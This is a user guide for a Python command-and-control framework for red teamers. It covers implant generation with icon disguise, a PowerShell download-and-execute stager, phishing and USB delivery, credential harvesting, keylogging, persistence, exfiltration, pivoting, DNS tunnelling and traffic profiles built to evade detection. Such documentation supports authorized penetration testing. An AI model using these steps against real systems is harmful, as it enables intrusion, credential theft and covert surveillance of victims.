# C2 Tool — User Guide for Beginner Red Team Researchers

> **DISCLAIMER**: This tool is for authorized penetration testing and educational
> purposes only. Unauthorized access to computer systems is illegal. Always obtain
> written authorization before using this tool against any target.

---

## Table of Contents

1. [What Is This Tool?](#1-what-is-this-tool)
2. [Prerequisites](#2-prerequisites)
3. [Installation](#3-installation)
4. [Project Structure](#4-project-structure)
5. [Configuration](#5-configuration)
6. [Starting the Team Server](#6-starting-the-team-server)
7. [Generating and Deploying the Implant](#7-generating-and-deploying-the-implant)
8. [Basic Operations — Your First Session](#8-basic-operations--your-first-session)
9. [Command Reference](#9-command-reference)
10. [Advanced Features](#10-advanced-features)
11. [Malleable C2 Profiles (Traffic Shaping)](#11-malleable-c2-profiles-traffic-shaping)
12. [Mutual TLS (mTLS)](#12-mutual-tls-mtls)
13. [Troubleshooting](#13-troubleshooting)
14. [Security Hygiene](#14-security-hygiene)

---

## 1. What Is This Tool?

This is a modular Command-and-Control (C2) framework. In red team operations, a C2
framework has two components:

- **Team Server** — The machine you (the operator) control. It listens for callbacks
  from compromised hosts and sends commands to them.
- **Implant (Client)** — The lightweight agent that runs on the target machine. It
  periodically "beacons" (calls home) to the team server to check for commands,
  executes them, and returns the output.

Communication happens over HTTP (or HTTPS with mTLS) and all data is encrypted with
Fernet (AES-128-CBC) symmetric encryption.

---

## 2. Prerequisites

### Skills You Should Have

- Basic Linux command-line usage (navigating directories, running scripts)
- Basic understanding of networking (IP addresses, ports, HTTP requests)
- Basic Python knowledge (you don't need to be a developer, but you should understand
  how to install packages and run scripts)
- Understanding of red team methodology (reconnaissance, initial access, post-exploitation)

### Software Requirements

| Requirement        | Why                                                |
|--------------------|----------------------------------------------------|
| Python 3.10+       | The framework is written in Python                 |
| pip                | To install Python dependencies                     |
| Git                | To clone the repository                            |
| PyInstaller        | Only needed if you want to compile the implant     |
| openssl            | Only needed if you want to use mTLS                |

### Python Packages (installed via requirements.txt)

```
cryptography    — Fernet encryption
pyzipper        — AES-encrypted ZIP files
requests        — HTTP client
inputimeout     — Timed input for keep-alive
PyYAML          — YAML configuration parsing
websockets      — WebSocket transport (optional)
aiohttp         — Multi-operator async server (optional)
pyperclip       — Clipboard reads for `client clipboard` (optional)
```

---

## 3. Installation

### Step 1: Clone or Copy the Project

```bash
git clone <repository-url> c2_tool
cd c2_tool
```

### Step 2: Install Dependencies

```bash
pip install -r requirements.txt
```

### Step 3 (Optional): Install PyInstaller for Payload Compilation

```bash
pip install pyinstaller
```

This is only needed if you plan to generate compiled binary implants (EXE files).
For testing, you can run the Python client directly.

### Step 4: Verify the Installation

```bash
python run_server.py --help
python run_server.py --version    # c2-tool 0.1.0, or "c2-tool unknown" from a plain checkout
```

If this runs without errors, your environment is ready. `--version` works on all three
entry points (`run_server.py`, `run_client.py`, `generate_payload.py`) and on the
`c2-server` / `c2-client` / `c2-payload` console scripts; it prints and exits 0 without
reading a config or binding a port, so it is also the quickest way to tell which build
is running when you file a bug report.

---

## 4. Project Structure

```
c2_tool/
├── config/
│   ├── default.yaml          <-- Main configuration file
│   ├── config.py             <-- Config loader
│   ├── profile_handler.py    <-- Malleable profile engine
│   └── profiles/             <-- Traffic-shaping profiles
│       ├── jquery_cdn.yaml
│       └── amazon_cdn.yaml
│
├── c2/
│   ├── server/               <-- Team server code
│   ├── client/               <-- Implant code
│   ├── transport/            <-- mTLS, SOCKS proxy, WebSocket
│   ├── modules/              <-- Post-exploitation modules
│   ├── crypto/               <-- Encryption
│   ├── logging/              <-- SQLite activity log
│   └── version.py            <-- --version, read from the installed metadata
│
├── payloads/
│   └── generator.py          <-- Payload compiler
│
├── run_server.py             <-- START THE SERVER WITH THIS
├── run_client.py             <-- START THE CLIENT WITH THIS (for testing)
├── generate_payload.py       <-- Generate compiled implant
└── requirements.txt
```

---

## 5. Configuration

All settings live in `config/default.yaml`. Before your first run, you MUST change
at least the encryption key and the server address.

### Step 1: Copy the Default Config

```bash
cp config/default.yaml config.yaml
```

Now edit `config.yaml` (or just use `config/default.yaml` directly — the loader
falls back to it if no `config.yaml` exists).

### Step 2: Change the Encryption Key

```yaml
encryption:
  key: "MySecretKey2024!"          # <-- CHANGE THIS
  zip_password: "ZipP@ss2024!"     # <-- CHANGE THIS (for encrypted ZIPs)
```

**Important**: The key is padded to 32 bytes with the character 'P', then base64
encoded and used as a Fernet key. Both server and implant MUST use the same key.

### Step 3: Set the Server Address

```yaml
network:
  port: 8080
  bind_address: ""           # "" means listen on all interfaces
  c2_server: "10.0.0.5"      # <-- YOUR team server IP (or "localhost" for testing)
```

- `bind_address`: The IP/interface the server binds to. Use `""` for all interfaces.
- `c2_server`: The IP or hostname the implant connects to. Must be reachable from
  the target machine.

### Step 4: Adjust Beacon Timing

```yaml
beacon:
  sleep_seconds: 60           # Base sleep between callbacks
  jitter_percent: 20          # Random variation (±20%)
```

With sleep=60 and jitter=20, the implant will beacon every 48–72 seconds.
Higher sleep = less network traffic but slower command response.
Higher jitter = harder to detect via periodic-traffic analysis.

### Step 5: Set the Logging Database

```yaml
logging:
  enabled: true
  database: "c2_activity.db"   # SQLite file storing all sessions/commands/events
```

Activity logging records every session connection, command sent, and output received.
Useful for writing reports after an engagement.

A relative `logging.database` is resolved beside the config file, not the process
working directory.

### Step 6: Set the Upload Directory

```yaml
server:
  storage_dir: "incoming"   # resolved next to the config file
```

Uploads from `client upload`, screenshots, and other capture modules land in this
directory. A relative `storage_dir` is resolved beside the config file, the same
rule as `logging.database`, so starting the server from another directory still
writes evidence next to the config that named it.

---

## 6. Starting the Team Server

```bash
python run_server.py                  # bundled config/default.yaml
python run_server.py --port 8080      # non-privileged port (default is 8080)
python run_server.py config.yaml      # positional config path
python run_server.py -c config.yaml --host 127.0.0.1 --profile jquery_cdn
C2_CONFIG=config.yaml python run_server.py
```

You will see:

```
C2 server listening on 0.0.0.0:8080 (http) - c2-tool 0.1.0
Activity logging to c2_activity.db
operator@server:~$
```

The server prompt shows: `<account>@<hostname>:<cwd>$`
- Before any implant connects: `operator@server:~$`
- After connecting: `<user>@<target-hostname>:<cwd>$`

### Server-Side Commands

These are typed directly at the server prompt:

| Command        | Description                                      |
|----------------|--------------------------------------------------|
| `sessions`     | List all connected implants with their session IDs, last-beacon age and queued-command count |
| `use <id>`     | Switch to a specific implant session              |
| `kill <id>`    | Drop a session and everything queued for it. Does **not** signal the implant — use `client kill` for that. A `kill <pid>` whose argument is not a session id is still passed to the implant as a shell command |
| `prune [secs]` | Drop every session quiet for longer than N seconds (default 300, or `server.auto_switch_quiet_seconds` when set) and print what it removed |
| `help` / `?`   | Show the available console commands               |
| `exit` / `quit`| Stop the server (Ctrl-C also works)               |
| Anything else  | Queued as a command for the active implant        |

Every implant restart registers a **new** session id (`user@host@epoch`), so a
restarted implant leaves its previous id behind. `sessions` shows how long ago each
one beaconed; `prune` clears the dead ones in bulk, or `kill <id>` for one.

Set `server.auto_switch_on_new_session: true` to make a newly registered implant the
active session automatically when the old active one has gone quiet (quiet means no
beacon for `server.auto_switch_quiet_seconds`, which defaults to two full jittered
beacon intervals — about 144 s at the 60 s default). It is **off** by default so an
operator running several implants is not moved around underneath their typing; the
console prints a line when it does switch.

### Operator Authentication (opt-in)

The console used to be whatever stdin was attached. `operator_auth.enabled: true` puts
a token check in front of it:

```bash
python run_server.py --create-operator alice   # prints the token once; stores only a digest
python run_server.py --token <token>           # or export C2_OPERATOR_TOKEN=…, or be prompted
python run_server.py --list-operators          # usernames and last logins, never tokens
```

```yaml
operator_auth:
  enabled: true
  database: "operators.db"   # resolved next to the config file
  token: null                # prefer $C2_OPERATOR_TOKEN
```

**Off by default**, so the two-terminal loopback walkthrough in this guide needs no
token. When it is on, a missing or rejected token stops the server at startup with a
message naming the fix, rather than starting a console nobody vetted.

**What it does not do:** it does not authenticate the implant channel. A valid
`encryption.key` remains the only credential an implant presents, and the wire format
is unchanged. If you need the implant channel authenticated too, that is a protocol
change on both sides and is not implemented here.

---

## 7. Generating and Deploying the Implant

You have two options for running the implant:

### Option A: Run as Python Script (for testing/lab use)

Copy the entire project folder to the target machine. On the target:

```bash
python run_client.py
```

Or with a custom config:

```bash
python run_client.py config.yaml
```

Or use the environment variable:

```bash
C2_CONFIG=config.yaml python run_client.py
```

### Option B: Compile to Standalone Binary (for real engagements)

On your team server (or build machine):

```bash
python generate_payload.py -f exe -o agent
```

Arguments:

| Flag              | Description                              | Default      |
|-------------------|------------------------------------------|--------------|
| `-f, --format`    | Output format: `exe`, `onefile`, `onedir`| `payload.output_format` (else `exe`) |
| `-o, --output`    | Output filename                          | `c2_client`  |
| `-i, --icon`      | Path to icon file (for disguise)         | None         |
| `-c, --config`    | Config file path                         | auto-detect  |
| `--ps-stager`     | Generate PowerShell **stager** (not shellcode) | false   |
| `--ps-shellcode`  | Deprecated alias for `--ps-stager`       | false        |

Examples:

```bash
# Basic EXE
python generate_payload.py -f exe -o updater

# With custom icon
python generate_payload.py -f exe -o updater -i icons/notepad.ico

# PowerShell stager (downloads and executes the EXE)
python generate_payload.py --ps-stager -o stager
```

The PowerShell stager generates a `.ps1` file that downloads the compiled binary
from the team server and executes it hidden. You need to host the EXE yourself
(e.g., on a web server).

Note the name: `--ps-stager` emits a **download-and-run script**. It is not
shellcode and does no in-memory loading. `--ps-shellcode` still works as a
deprecated alias and prints a warning.

### Delivering the Implant

Common delivery methods (in authorized engagements):

1. **Phishing email** — Attach the EXE or link to it
2. **USB drop** — Place on a USB drive left in the target environment
3. **Exploitation** — Deploy via a vulnerability exploit
4. **Direct access** — If you already have shell access, transfer via SCP/HTTP

---

## 8. Basic Operations — Your First Session

### Scenario: Lab Environment (localhost testing)

**Terminal 1 — Start the server:**

```bash
python run_server.py
```

Output:
```
C2 server listening on 0.0.0.0:8080 (http) - c2-tool 0.1.0
operator@server:~$
```

**Terminal 2 — Start the client (simulates the target):**

```bash
python run_client.py
```

**Back in Terminal 1 — You should see the session register:**

```
operator@server:~$ sessions
  1: testuser@my-laptop@1717286400.0 *
```

### Sending Your First Command

Now type a shell command — it will be queued and delivered on the next beacon:

```
operator@server:~$ whoami
```

After the implant's next beacon cycle (default: 48–72 seconds), you'll see output:

```
testuser
```

### Working with Multiple Sessions

```
operator@server:~$ sessions
  1: alice@workstation-01@1717286400.0 *
  2: bob@server-dc01@1717286500.0

operator@server:~$ use 2
Switched to session 2

bob@server-dc01:~$ hostname
```

The `*` marks your currently active session.

---

## 9. Command Reference

### Shell Commands (no prefix)

Any text that does NOT start with `client` or `cd` is executed as a shell command
on the target:

```
whoami              # Run whoami on target
ipconfig /all       # Windows network config
ifconfig            # Linux network config
cat /etc/passwd     # Read file on Linux target
dir C:\Users        # List directory on Windows target
```

### Directory Navigation

```
cd /tmp             # Change directory on target
cd C:\Users\Admin   # Windows path
```

The server prompt updates to show the current working directory on the target.

### Implant Commands (all prefixed with `client`)

#### File Transfer

```
client download /etc/shadow       # Download file FROM server TO implant
client upload /home/user/docs.zip # Upload file FROM implant TO server
```

- **download**: The file must exist on the team server. It gets sent to the implant's
  current working directory.
- **upload**: The file must exist on the implant. It gets saved to
  `server.storage_dir` on the team server (default `incoming/`), resolved beside
  the config file.

#### File Encryption

```
client zip /home/user/secrets.txt     # AES-encrypt a file into .zip
client unzip /home/user/secrets.txt.zip  # Decrypt and extract
```

Uses the `zip_password` from your config. Useful for exfiltrating sensitive data
with an extra layer of encryption.

#### Implant Control

```
client sleep 300     # Make implant sleep for 300 seconds (5 minutes)
client kill          # Terminate the implant process
```

**Warning**: `client kill` is permanent. The implant will exit and you lose access
to that host unless you have another persistence mechanism.

`client kill`, Ctrl-C, `SIGTERM` and `SIGHUP` all take the same clean-shutdown path:
the persistent PTY's forked shell is closed, the SOCKS5 proxy listener is stopped, and
the process exits 0. That matters when the implant runs under a supervisor — `systemd`,
Docker, or a task scheduler sends `SIGTERM`, and before this was fixed the process died
from the signal itself, orphaning the PTY child and leaving port 11080 bound.

#### Persistent Shell (PTY) — Linux/macOS Only

A regular shell command runs in a non-interactive subprocess (no environment, no
shell built-ins like `source` or `alias`). PTY mode gives you a full interactive
shell session:

```
client pty start              # Start interactive PTY shell
client pty whoami             # Run command in PTY
client pty sudo -l            # Run sudo (works in PTY, not in basic shell)
client pty vim /etc/hosts     # Interactive editors work in PTY
client pty close              # Close the PTY session
```

**When to use PTY**: Anytime you need interactive programs (vim, top, sudo, su,
mysql client, etc.) or shell features like aliases and environment variables.

#### Persistence

Keep access to the target even after reboot:

```
client persist cron       # Add a cron job (Linux)
client persist systemd    # Create a systemd service (Linux, needs root)
client persist registry   # Add to Windows Registry Run key
client persist task       # Create a Windows Scheduled Task
```

**Warning**: Persistence mechanisms survive reboots. Make sure you clean up after
authorized engagements. Always document what you installed.

#### SOCKS5 Proxy (Pivoting)

Turn the implant into a SOCKS5 proxy to route traffic through the target:

```
client socks start 1080    # Start SOCKS5 proxy on port 1080
client socks stop          # Stop the proxy
```

After starting, configure your tools (Proxychains, nmap, etc.) to use the implant's
IP:1080 as a SOCKS5 proxy. This lets you scan and access internal networks that are
only reachable from the compromised host.

Example with Proxychains:

```bash
# In /etc/proxychains.conf, add:
socks5 <implant-ip> 1080

# Then:
proxychains nmap -sT -Pn 10.10.10.0/24
```

#### Port Scanning

Scan internal hosts from the implant:

```
client scan 192.168.1.0/24               # Scan default ports on subnet
client scan 10.0.0.1 80,443,8080,3389    # Specific ports
client scan 172.16.0.5 1-1024 2          # Port range with 2s timeout
```

#### Screenshot Capture

```
client screenshot                  # Auto-detect save path
client screenshot /tmp/screen.png  # Specify save path
```

Cross-platform: uses GDI on Windows, `screencapture` on macOS, `scrot` on Linux.
On Windows the image is saved as PNG when Pillow happens to be installed and as a BMP
when it is not (Pillow is not a dependency), and the returned path carries the matching
extension. `client screenshot` uploads whatever path it is given, so a
`client screenshot shot.png` on a Pillow-less Windows host arrives as `shot.bmp`.

#### Keylogger

```
client keylog start      # Start logging keystrokes
client keylog status     # Check if keylogger is running
client keylog dump       # Retrieve captured keystrokes
client keylog stop       # Stop logging
```

Platform-specific:
- Windows: GetAsyncKeyState polling
- Linux: Reads from `/dev/input/event*` (may need root)
- macOS: Uses `pynput` (needs Accessibility permissions)

#### Credential Harvesting

```
client credharvest all       # Try all methods
client credharvest ssh       # SSH private keys
client credharvest chrome    # Chrome/Edge saved passwords
client credharvest history   # Shell history (bash, zsh)
client credharvest wifi      # Saved WiFi passwords
```

#### Reverse Port Forwarding

Expose a remote service through the implant to your team server:

```
client rportfwd create 1 8888 10.0.0.100 3389   # Forward local:8888 -> remote:3389
client rportfwd list                              # Show active tunnels
client rportfwd remove 1                          # Close tunnel #1
```

Use case: Access an internal RDP server (10.0.0.100:3389) by connecting to
the implant's port 8888 through the reverse tunnel.

#### P2P Pivot Chaining

Chain implants together so that deeply nested hosts beacon through intermediate hops:

```
client p2p create_pivot jump01 10.0.0.5 4444   # Create pivot node
client p2p create_leaf leaf01 10.0.0.5 4444    # Connect leaf to pivot
```

The pivot implant relays traffic between the team server and leaf implants.

#### DNS Tunnel

Covert channel over DNS TXT records:

```
client dns server start example.com mykey      # Start DNS tunnel server
client dns client query example.com mykey sid1 "data here"  # Client query
```

Requires DNS delegation of the tunnel domain to the implant host.

#### Standalone Async Server (`multi_op`)

A small aiohttp server with token authentication and its own session table. It is a
**lab module**, not the team server:

Operators are created and listed with the module:

```
client multiop operator create alice            # create an operator + token
client multiop operator list
```

Read this honestly before using it:

- **Separate state.** Sessions registered here are not visible to
  `run_server.py`, and its command queue is separate from the team server's. Two
  instances of it do not share state either. It is "several operators on *this*
  server", not "several operators on the team server".
- **Do not start it from the console.** `client multiop server start` runs
  `web.run_app()` to completion, so it stalls that implant's beacon loop for as long as
  the server is up: the console stops hearing from that implant, and nothing can be
  delivered to stop it. Call the module directly in a lab instead:

  ```python
  from c2.modules.multi_op import AsyncC2Server
  AsyncC2Server("127.0.0.1", 9090).start()   # Ctrl-C to stop
  ```

- Operators authenticate with tokens stored in `operators.db`. That is the same table
  schema the team server's `operator_auth` uses, so pointing both at one file lets
  either recognise the other's operators — but `multi_op` uses `operators.db` in the
  current directory while the team server resolves it next to its config, and by
  default they are different files. Console credentials on the team server are opt-in
  and cover the console only — see §6.

This is a deliberate demotion: making the real server multi-operator means sharing
`SessionManager` across a synchronous and an async server, which is a rewrite, not a
small feature.

#### Generic Module Execution

```
client module portscan 192.168.1.1 80,443      # Run portscan module directly
client module <name> [args...]                  # Run any module from c2/modules/
```

#### Aliases and Scripts

```bash
client alias create greet echo hello     # Save a command as an alias
client alias list                        # Show saved aliases
client exec greet                        # Run it
client alias remove greet                # Delete it
client exec run                          # Run every saved alias in order
```

Aliases are plain files under `c2/client/.aliases/` on the **implant**, so they persist
across beacons but not across a reinstall. `client exec <anything-else>` runs the text as
a raw shell command.

#### Activity Reports

`activity_report` reads the SQLite log the **server** wrote, so it runs where the
database is: at the **operator console**, as `report`.

```
report                  # everything: sessions, commands, timeline
report sessions         # session summary
report commands         # command statistics
report timeline         # recent events and commands
report export           # write JSON next to the database, in .reports/
```

The console passes its own resolved database path to the module, so it reports on
the file the running server is actually writing, no matter which directory either
process was started from. `export` lands in a `.reports/` directory beside that
database, not inside the source tree.

`client report` does **not** do this: the database is on the server, so the implant
has nothing to read. It now answers with that fact and names the console verb,
rather than printing a path it looked for on the implant.

If you need a report while the server is not running, call the module directly. It
finds the database in this order:

1. `--db PATH` on the command
2. `$C2_ACTIVITY_DB`
3. `logging.database` in the config, resolved **next to the config file** — so a
   relative `"c2_activity.db"` is found no matter which directory you run from
4. `c2_activity.db` in the current directory

```bash
python3 -c "from c2.modules import activity_report; print(activity_report.run(['commands']))"
python3 -c "from c2.modules import activity_report; print(activity_report.run(['all']))"
python3 -c "from c2.modules import activity_report; print(activity_report.run(['export', '--db', '/path/to/c2_activity.db']))"
```

When it finds nothing it prints the exact path it tried, rather than a bare
"not found".

---

## 10. Advanced Features

### Environment Variable Overrides

Set these to change behavior without editing config files:

| Variable      | Purpose                                |
|---------------|----------------------------------------|
| `C2_CONFIG`   | Path to config file                    |
| `C2_PROFILE`  | Name of malleable profile to use       |
| `C2_ACTIVITY_DB` | Path to the activity SQLite database for `activity_report` when no `--db` is given |

```bash
C2_PROFILE=jquery_cdn python run_server.py
```

### Keep-Alive for Long Idle Connections

If you're running the server behind a cloud load balancer (Azure, AWS) that
kills idle connections after ~4 minutes, configure:

```yaml
server:
  input_timeout: 240          # Timeout in seconds
  keep_alive_cmd: "date +%R"  # Command sent on timeout (Linux)
  # keep_alive_cmd: "time /T" # For Windows targets
```

### Custom HTTP Paths

Change the default beacon paths to avoid signature-based detection:

```yaml
http:
  cmd_request_path: "/api/v2/check?id="
  file_request_path: "/static/assets?file="
  file_upload_path: "/api/v2/upload"
  response_path: "/api/v2/report"
  cwd_response_path: "/api/v2/status"
  user_agent: "MyCustomAgent/1.0"
```

### Using an HTTP Proxy

If the implant needs to egress through a corporate proxy:

```yaml
http:
  proxy: "http://proxy.corp.local:8080"
```

### WebSocket Command Channel (opt-in)

`transport.type` selects how a *command* reaches the implant. Both sides read the
same config, so they always agree:

```yaml
transport:
  type: "websocket"    # default is "http": poll GET /book every beacon interval
  ws_port: 8765        # its own port; 0 binds an ephemeral one and prints it
  ws_path: "/ws"
```

With `websocket`, the implant holds one connection open and the server pushes
commands down it, so a queued command lands immediately instead of waiting for the
next poll. Everything else is unchanged: the same Fernet envelope inside each frame,
the same per-session queue, the same one-row-per-command activity log, and the same
`client kill` semantics.

The HTTP listener stays up on `network.port` in both modes, because file transfer
(`client upload` / `client download`, screenshot exfiltration) is HTTP on either
transport — so `websocket` adds a port rather than replacing one. `transport.ws_port`
must differ from `network.port`; the server refuses to start otherwise.

The implant needs the optional extra: `pip install "c2-tool[websocket]"` (or
`pip install "websockets>=15.0"` — the transport needs 15.0 or newer, because the
keepalive keywords it sends do not exist before then). An HTTP-only implant never
imports it. An old `websockets` is refused at startup with a message naming the
installed version rather than retried as an unreachable server.

---

## 11. Malleable C2 Profiles (Traffic Shaping)

Profiles make your C2 traffic look like legitimate web traffic (e.g., jQuery CDN
requests, Amazon API calls). This helps evade network monitoring and IDS/IPS rules.

### Activating a Profile

In `config/default.yaml`:

```yaml
profile: jquery_cdn    # or "amazon_cdn"
```

Or via environment variable:

```bash
C2_PROFILE=jquery_cdn python run_server.py
```

### What Profiles Change

1. **URI paths** — Instead of `/book?isbn=...`, traffic uses
   `/ajax/libs/jquery/3.7.1/jquery.min.js?v=abc123`
2. **Headers** — User-Agent, Accept, Accept-Language, Referer are set to look like
   a real browser requesting CDN assets
3. **Rotation** — User-Agent, Accept-Language, and Referer rotate randomly from a
   list so traffic doesn't fingerprint to a single browser
4. **Random suffixes** — Every request gets a `?v=randomstring` appended to look
   like cache-busting
5. **Response shaping** — Server replies carry the profile's response headers, status
   and decoy body (`response_headers`, `response_body`, `response_status`), with
   `http.default_response` covering unknown paths, so the reply matches the request
   profile instead of a bare status line

The HTTP verb is fixed by the protocol (GET to poll and download, POST for
output and cwd, PUT for upload). Profiles shape URIs and headers only.

### Built-in Profiles

- **jquery_cdn** — Mimics cdnjs.cloudflare.com jQuery requests
- **amazon_cdn** — Mimics Amazon API/CDN traffic

### Creating Custom Profiles

Create a YAML file in `config/profiles/`:

```yaml
profile:
  name: "my_custom_profile"
  description: "Mimics internal corporate API"

http:
  request:
    uri_pattern: "/api/v3/healthcheck"
    uri_random_suffix: true
    headers:
      User-Agent: "CorpApp/2.1"
      Accept: "application/json"
    user_agent_rotation:
      enabled: true
      list:
        - "CorpApp/2.1"
        - "CorpApp/2.0"
        - "CorpApp/1.9"

  response:
    uri_pattern: "/api/v3/events"
    headers:
      Content-Type: "application/json"
    post_key: "events"

  file_request:
    uri_pattern: "/api/v3/assets"
    uri_random_suffix: true
    headers:
      Accept: "*/*"

  file_upload:
    uri_pattern: "/api/v3/upload"
    headers:
      Content-Type: "application/octet-stream"

  cwd_response:
    uri_pattern: "/api/v3/status"
    headers:
      Content-Type: "application/json"
    post_key: "status"
```

---

## 12. Mutual TLS (mTLS)

Encrypted transport with certificate pinning: the network traffic itself is TLS-encrypted,
not just the Fernet payload inside it. With mTLS on, an attacker who has stolen the
Fernet key still cannot talk to the server without a certificate signed by your CA, and
the client refuses a server whose certificate is not the pinned one.

**Opt-in and off by default.** With `mtls.enabled: false` (the shipped default) both
sides speak plain HTTP exactly as before. Setting it to `true` switches the server to
`https` with `CERT_REQUIRED` and the client to an `https://` session. The payload format
is unchanged either way — same Fernet envelope, same paths, same commands.

### Step 1: Generate Certificates

You need `openssl` on PATH. One call generates the CA plus both leaf certificates,
with the subjectAltName entries that modern verification requires:

```bash
python3 -c "
from c2.transport import mtls
certs = mtls.setup_certs('.', 'localhost', subject_alt_names=['localhost', '127.0.0.1'])
print('pin this fingerprint:', certs['server_fingerprint'])
"
```

That writes `ca.crt`, `ca.key`, `localhost.server.crt`, `localhost.server.key`,
`c2client.crt` and `c2client.key` (plus the `ca.srl` serial file openssl keeps).

**Pass the names your client will dial** as `subject_alt_names`. A certificate whose only
identity is the legacy `CN=` fails hostname verification against `https://127.0.0.1` with
an "IP address mismatch" that looks like a code bug rather than a certificate problem.
`server_hostname` (the second argument) is the CN.

> Leaf keys are 2048-bit on purpose: OpenSSL 3.0 rejects 1024-bit keys outright with
> `EE_KEY_TOO_SMALL`. The CA is 4096-bit.

### Step 2: Configure mTLS

Turn it on in the config both sides read:

```yaml
mtls:
  enabled: true
  ca_cert: "ca.crt"
  ca_key: "ca.key"
  server_cert: "localhost.server.crt"
  server_key: "localhost.server.key"
  client_cert: "c2client.crt"
  client_key: "c2client.key"
  pinned_server_fingerprint: "9d04...b3224"   # from setup_certs, or `openssl x509 -fingerprint -sha256`
```

Relative paths resolve against the config file's directory, the same rule as
`logging.database`, so certificates can live beside the config. The fingerprint may keep
its colons and capitals — it is normalised — but it must be the SHA-256 **of the server
certificate**, not the CA.

### Step 3: Distribute Certificates

- Server needs: `ca.crt`, the server certificate and key.
- Implant needs: `ca.crt`, the client certificate and key, and the pinned fingerprint.

Both sides verify each other against the CA, so a client without a certificate is refused
during the handshake and never reaches the HTTP handler. The pin is a second lock: even a
certificate signed by your CA is rejected if its fingerprint is not the one configured.

### What is not covered

- **mTLS and `http.proxy` cannot be combined.** A TLS-terminating proxy would drop both
  the client certificate and the pin, so the client refuses to start rather than silently
  downgrading. Pick one.
- There is no certificate rotation or revocation: rotating means regenerating the leaves,
  updating both configs and the pin, then restarting both sides.

---

## 13. Troubleshooting

### "Connection refused" when implant tries to beacon

- Check the server is running: `python run_server.py`
- Check the port matches in config (default: 8080)
- Check firewall rules: `sudo ufw allow 8080/tcp` or `iptables -L`
- Check `c2_server` in config points to the correct IP

### Implant connects but commands show no output

- The beacon interval is 60s ± 20% by default. Wait at least 90 seconds.
- Lower the beacon time for testing: `sleep_seconds: 5`, `jitter_percent: 10`
- Check that both server and implant use the same encryption key

### "InvalidToken" decryption errors

- The encryption key in config doesn't match between server and implant
- Ensure you're using the same `config.yaml` (or same key values) on both sides

### PyInstaller build fails

- Make sure PyInstaller is installed: `pip install pyinstaller`
- Try building with verbose output to see the error
- Some modules require hidden imports — add them to the `hidden_imports` config list

### Keylogger returns nothing

- **Linux**: Needs root or `input` group membership to read `/dev/input/event*`
- **macOS**: Needs Accessibility permissions in System Preferences > Security
- **Windows**: Should work out of the box with GetAsyncKeyState

### Port scan returns no results

- The implant must have network connectivity to the target hosts
- TCP connect scans require the implant to reach the target ports
- Check local firewall rules on the implant host

### SOCKS proxy can't reach internal hosts

- The implant must have network access to the target segment
- Use `client socks start` on an implant that's on the internal network
- Configure Proxychains or your tool to point to `<implant-ip>:1080`

### Server shows no prompt / seems to hang

- With stdin closed or redirected (`</dev/null`, a daemon, systemd), the server prints
  `stdin closed - serving headless, press Ctrl-C to stop` and keeps serving. That is
  expected: the HTTP listener runs on a background thread, so implants still work.
- `input_timeout` only applies on an interactive TTY; `inputimeout` cannot select a
  pipe, so it falls back to plain `input()`.
- Try `Ctrl+C` to restart cleanly.

---

## 14. Security Hygiene

### Before the Engagement

1. **Change all default keys** — The default encryption key ("YOUR KEY") is public
2. **Change default paths** — Default HTTP paths (`/book`, `/author`, etc.) are
   fingerprintable
3. **Use a malleable profile** — Makes traffic look legitimate
4. **Set appropriate beacon timing** — Fast beacons (= 5s) are loud; slow beacons
   (= 300s) are stealthy but slow to respond

### During the Engagement

1. **Log everything** — Activity logging helps with report writing
2. **Don't persist on production servers** — Unless specifically authorized
3. **Clean up uploaded files** — `server.storage_dir` (default `incoming/` beside
   the config file) stores exfiltrated data

### After the Engagement

1. **Kill all implants** — `client kill` on every active session
2. **Remove persistence** — Manually remove cron jobs, systemd services, registry
   keys, scheduled tasks you installed
3. **Secure the activity database** — `c2_activity.db` contains all captured output
4. **Delete certificate files** — If you generated them, clean up `.crt` and `.key`
5. **Rotate all passwords** — Any passwords used during testing should be changed

### Files to Never Commit to Git

```
config.yaml            # Contains your real keys
*.crt, *.key           # Certificates
c2_activity.db         # Engagement data
operators.db           # Operator token digests (console auth)
incoming/              # Exfiltrated files
temp.py                # Scratch files
```

Add these to your `.gitignore`.

---

## Quick Start Cheat Sheet

```bash
# 1. Install
pip install -r requirements.txt

# 2. Configure
cp config/default.yaml config.yaml
# Edit config.yaml: set encryption.key, network.c2_server, network.port

# 3. Start server
python run_server.py

# 4. Test: start client in another terminal
python run_client.py

# 5. On the server prompt:
sessions                # See connected implants
whoami                  # Run command on active implant
cd /tmp                 # Navigate on implant
client upload secret.txt  # Exfil a file

# 6. For production: compile the implant
pip install pyinstaller
python generate_payload.py -f exe -o agent

# 7. After engagement: clean up
client kill             # On each session
```
